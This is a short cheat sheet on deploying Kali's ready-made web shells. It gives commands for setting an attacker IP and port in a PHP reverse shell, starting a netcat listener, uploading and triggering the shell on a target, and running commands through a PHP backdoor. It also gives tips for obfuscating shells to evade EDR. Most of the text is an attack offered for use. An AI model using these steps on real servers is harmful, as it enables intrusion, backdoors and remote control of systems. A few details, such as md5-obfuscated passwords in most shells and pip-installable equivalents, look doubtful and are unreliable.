# Introduction

+ Kali ships a collection of ready-made web shells in `/usr/share/webshells/` covering PHP, JSP, ASP, ASPX, and ColdFusion.
+ These shells are grouped by language and by function (reverse shells, simple cmd, file upload, etc.).
+ Most shells include a hardcoded password, obfuscated with md5, that you must edit for your host.
+ Widely used when you already have file upload or LFI remote code execution on a web server.

# Commands

1. **List the available web shells by language:**
```bash
$ ls /usr/share/webshells/
$ ls /usr/share/webshells/php/
```
+ Categories: `php`, `jsp`, `asp`, `aspx`, `cfm`.

2. **Copy a PHP reverse shell and edit it for your attacker IP/port:**
```bash
$ cp /usr/share/webshells/php/php-reverse-shell.php /tmp/shell.php
$ sed -i 's/127.0.0.1/192.168.1.10/; s/1234/4444/' /tmp/shell.php
```

3. **Start a listener on your machine before dropping the shell:**
```bash
$ nc -lvnp 4444
```

4. **Upload the shell (via an exposed upload form or LFI) then trigger it:**
```bash
$ curl http://target.com/uploads/shell.php
```
+ You should get a shell connection on your netcat listener.

5. **Use a simple PHP command shell for quick cmd executions:**
```bash
$ cp /usr/share/webshells/php/php-backdoor.php /tmp/cmd.php
```
+ Browse to it and pass `?cmd=id` or use the form.

## Options

+ `php-reverse-shell.php` sends an interactive reverse shell; edit `$ip` and `$port` variables.
+ `php-backdoor.php` accepts a `cmd` GET parameter to run one-liners.
+ `jsp-reverse.jsp` and `aspx` variants work the same way for Java/ASP.NET servers.
+ Check the `Permissions` matrix on the shell file — shell must be writable/readable by the web server user.

## Notes

+ Authorization: dropping web shells is an attack action — only do it on systems you are authorized to test.
+ Pre-installed on Kali at `/usr/share/webshells/`; no install needed.
+ Arch: no distro package — clone the Kali `webshells` package source from git, or `pip install` equivalents; shells are plain text files that run anywhere.
+ Always change the hardcoded password/IP/port before uploading — stock copies are well known to defenders.
+ Uploaded shells are logged and often flagged by EDR; rename and obfuscate for real engagements.
